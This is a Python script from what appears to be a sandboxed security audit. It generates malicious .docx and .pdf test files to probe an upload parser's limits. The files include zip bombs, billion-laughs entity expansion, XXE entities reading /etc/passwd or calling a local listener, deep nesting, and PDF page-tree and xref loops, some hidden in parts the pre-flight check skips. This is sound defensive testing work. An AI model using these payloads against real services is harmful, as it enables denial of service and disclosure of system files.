"""Audit 12-03 phase 5: generate the parser resource cases (run INSIDE the range sandbox).

    python gen_parser_cases.py <out dir>

Every file is small on disk (the largest is a few MB); what it costs is decided
by the parser that opens it. Nothing here is committed but this script. The
sizes are the mild ones the range run used; the comments say what was scaled.
"""
import io
import os
import sys
import zipfile
import zlib

OUT = sys.argv[1] if len(sys.argv) > 1 else "files"
os.makedirs(OUT, exist_ok=True)

W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
CT_DOCX = ('<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
           '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
           '<Default Extension="xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
           '<Default Extension="svg" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
RELS = ('<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="{target}"/></Relationships>')
TEXT = "Recursion is when a function calls itself until it reaches a base case. " * 3


def doc_xml(body: str, prolog: str = "") -> bytes:
    return (f'<?xml version="1.0" encoding="UTF-8"?>{prolog}<w:document {W}><w:body>{body}</w:body></w:document>').encode()


def docx(name: str, main: bytes, *, target: str = "word/document.xml", extra: dict | None = None,
         decoy: bytes | None = None) -> None:
    """A minimal .docx whose main part is `target`. When the target is not
    word/document.xml, a small decoy sits there (the upload sniffer wants it)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("[Content_Types].xml", CT_DOCX)
        z.writestr("_rels/.rels", RELS.format(target=target))
        if target != "word/document.xml":
            z.writestr("word/document.xml", decoy or doc_xml(f"<w:p><w:r><w:t>{TEXT}</w:t></w:r></w:p>"))
        z.writestr(target, main)
        for k, v in (extra or {}).items():
            z.writestr(k, v)
    write(name, buf.getvalue())


def write(name: str, data: bytes) -> None:
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)
    print(f"{name:34s} {len(data):>10,d} bytes")


para = lambda n: "<w:p/>" * n
ok_p = f"<w:p><w:r><w:t>{TEXT}</w:t></w:r></w:p>"

# ── Office: what the pre-flight (archive_limits.check_office_xml) should refuse ──
docx("ok.docx", doc_xml(ok_p))
docx("zip_single_250mb.docx", doc_xml(ok_p), extra={"word/big.xml": b"<a>" + b" " * (250 * 1024 * 1024) + b"</a>"})
docx("zip_media_190mb.docx", doc_xml(ok_p), extra={"word/media/big.bin": b"\0" * (190 * 1024 * 1024)})
docx("zip_10001_entries.docx", doc_xml(ok_p), extra={f"word/p{i}.xml": b"<a/>" for i in range(10_001)})
docx("markup_600k.docx", doc_xml(ok_p + para(600_000)))
docx("markup_490k.docx", doc_xml(ok_p + para(490_000)))            # just under MAX_XML_MARKUP
docx("text_node_60mb.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}" + "A" * (60 * 1024 * 1024) + "</w:t></w:r></w:p>"))
docx("attr_60mb.docx", doc_xml(f'<w:p w:rsidR="' + "A" * (60 * 1024 * 1024) + f'"><w:r><w:t>{TEXT}</w:t></w:r></w:p>'))
docx("deep_5k.docx", doc_xml(ok_p + "<w:p>" + "<w:r>" * 5_000 + "<w:t>x</w:t>" + "</w:r>" * 5_000 + "</w:p>"))
docx("deep_200k.docx", doc_xml(ok_p + "<w:p>" + "<w:r>" * 200_000 + "<w:t>x</w:t>" + "</w:r>" * 200_000 + "</w:p>"))
LOL = ('<!DOCTYPE d [<!ENTITY a "' + "A" * 1000 + '">' + "".join(
    f'<!ENTITY {chr(98 + i)} "{("&" + chr(97 + i) + ";") * 10}">' for i in range(8)) + "]>")
docx("billion_laughs.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&i;</w:t></w:r></w:p>", prolog=LOL))
XXE_FILE = '<!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
XXE_HTTP = '<!DOCTYPE d [<!ENTITY x SYSTEM "http://127.0.0.1:5998/xxe-docx"><!ENTITY % p SYSTEM "http://127.0.0.1:5998/xxe-param"> %p;]>'
docx("xxe_file.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&x;</w:t></w:r></w:p>", prolog=XXE_FILE))
docx("xxe_http.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&x;</w:t></w:r></w:p>", prolog=XXE_HTTP))

# ── Office: the same payloads in a part the pre-flight skips ("media/" or ".svg"),
#    made the MAIN part through _rels/.rels (mammoth follows the relationship) ──
docx("hidden_ok.docx", doc_xml(f"<w:p><w:r><w:t>HIDDEN-PART-CANARY {TEXT}</w:t></w:r></w:p>"), target="word/media/document.xml")
docx("hidden_markup_600k.docx", doc_xml(ok_p + para(600_000)), target="word/media/document.xml")
docx("hidden_markup_1200k.docx", doc_xml(ok_p + para(1_200_000)), target="word/media/document.xml")
docx("hidden_markup_2400k.docx", doc_xml(ok_p + para(2_400_000)), target="word/media/document.xml")
docx("hidden_svg_markup_600k.docx", doc_xml(ok_p + para(600_000)), target="word/document.svg")
docx("hidden_billion_laughs.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&i;</w:t></w:r></w:p>", prolog=LOL), target="word/media/document.xml")
docx("hidden_xxe_file.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&x;</w:t></w:r></w:p>", prolog=XXE_FILE), target="word/media/document.xml")
docx("hidden_xxe_http.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}&x;</w:t></w:r></w:p>", prolog=XXE_HTTP), target="word/media/document.xml")
docx("hidden_text_200mb.docx", doc_xml(f"<w:p><w:r><w:t>{TEXT}" + "A" * (190 * 1024 * 1024) + "</w:t></w:r></w:p>"), target="word/media/document.xml")

# a zip inside a zip, and a file whose name and bytes disagree
inner = io.BytesIO()
with zipfile.ZipFile(inner, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("a.bin", b"\0" * (150 * 1024 * 1024))
docx("nested_zip.docx", doc_xml(ok_p), extra={"word/embeddings/inner.zip": inner.getvalue()})
with open(os.path.join(OUT, "ok.docx"), "rb") as _docx:
    write("zip_named.pdf", _docx.read())
write("empty.pdf", b"")


# ── PDF ──────────────────────────────────────────────────────────────────────
def pdf(objs: list[bytes], *, root: int = 1, trailer_extra: bytes = b"") -> bytes:
    out = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offs = []
    for i, body in enumerate(objs, 1):
        offs.append(len(out))
        out += b"%d 0 obj\n" % i + body + b"\nendobj\n"
    xref = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1)
    for o in offs:
        out += b"%010d 00000 n \n" % o
    out += b"trailer\n<< /Size %d /Root %d 0 R %s>>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, root, trailer_extra, xref)
    return bytes(out)


def stream(d: bytes, data: bytes, flate: bool = True) -> bytes:
    raw = zlib.compress(data, 9) if flate else data
    f = b" /Filter /FlateDecode" if flate else b""
    return b"<< " + d + f + b" /Length %d >>\nstream\n" % len(raw) + raw + b"\nendstream"


FONT = b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"
LINE = b"BT /F1 12 Tf 72 720 Td (Recursion is when a function calls itself until it reaches a base case.) Tj ET\n"


def one_page(content: bytes, *, resources: bytes = b"/Font << /F1 4 0 R >>", extra_objs: list[bytes] | None = None,
             mediabox: bytes = b"[0 0 612 792]", pages: int = 1) -> bytes:
    kids = b" ".join(b"3 0 R" for _ in range(pages))
    objs = [b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [" + kids + b"] /Count %d >>" % pages,
            b"<< /Type /Page /Parent 2 0 R /MediaBox " + mediabox + b" /Resources << " + resources + b" >> /Contents 5 0 R >>",
            FONT, content] + (extra_objs or [])
    return pdf(objs)


write("ok.pdf", one_page(stream(b"", LINE * 3)))
# text operators: pypdf's extract_text walks these in Python, in the calling process, with no deadline
for mb, pages in ((1, 1), (4, 1), (16, 1), (4, 50), (64, 1), (64, 50)):
    write(f"text_ops_{mb}mb_x{pages}.pdf", one_page(stream(b"", LINE * (mb * 1024 * 1024 // len(LINE))), pages=pages))
# path operators with no text: native finds < 50 chars, so the OCR path (pre-flight + sandboxed pdfium) runs
PATH = b"0 0 m 600 700 l 10 700 l 600 10 l S\n"
for mb in (8, 64):
    write(f"path_ops_{mb}mb.pdf", one_page(stream(b"", PATH * (mb * 1024 * 1024 // len(PATH)))))
write("flate_300mb_content.pdf", one_page(stream(b"", b" " * (300 * 1024 * 1024))))
# an image declaring far more pixels than its few bytes hold
img = lambda w, h: stream(b"/Type /XObject /Subtype /Image /Width %d /Height %d /ColorSpace /DeviceGray /BitsPerComponent 8" % (w, h), b"\0" * 4096)
for w in (50_000, 15_000):
    write(f"image_{w}px.pdf", one_page(stream(b"", b"q 612 0 0 792 0 0 cm /Im0 Do Q\n"), resources=b"/XObject << /Im0 6 0 R >>", extra_objs=[img(w, w)]))
write("mediabox_huge.pdf", one_page(stream(b"", PATH * 10), mediabox=b"[0 0 14400 14400]"))
# page tree: many pages, and a Kids array that points back at its parent
write("pages_200k.pdf", one_page(stream(b"", LINE * 3), pages=200_000))
cyc = [b"<< /Type /Catalog /Pages 2 0 R >>", b"<< /Type /Pages /Kids [2 0 R 3 0 R] /Count 1000000 >>",
       b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
       FONT, stream(b"", LINE * 3)]
write("page_tree_cycle.pdf", pdf(cyc))
write("nested_array_100k.pdf", pdf([b"<< /Type /Catalog /Pages 2 0 R /X " + b"[" * 100_000 + b"]" * 100_000 + b" >>"] + cyc[1:2] + cyc[2:]))
# an object stream that claims a huge object count, and an xref chain that points at itself
objstm = stream(b"/Type /ObjStm /N 2000000000 /First 10", b"7 0 8 5 " + b"<<>> " * 4)
write("objstm_giant_n.pdf", one_page(stream(b"", LINE * 3), extra_objs=[objstm]))
base = one_page(stream(b"", LINE * 3))
at = base.rfind(b"startxref")
xref_at = int(base[at:].split()[1])
write("xref_prev_loop.pdf", base.replace(b"/Root 1 0 R ", b"/Root 1 0 R /Prev %d " % xref_at))
try:
    from pypdf import PdfReader, PdfWriter
    w = PdfWriter(clone_from=PdfReader(io.BytesIO(base)))
    w.encrypt("aud-p5-secret", algorithm="RC4-128")
    b = io.BytesIO(); w.write(b); write("encrypted.pdf", b.getvalue())
except Exception as e:  # noqa: BLE001
    print("encrypted.pdf skipped:", e)
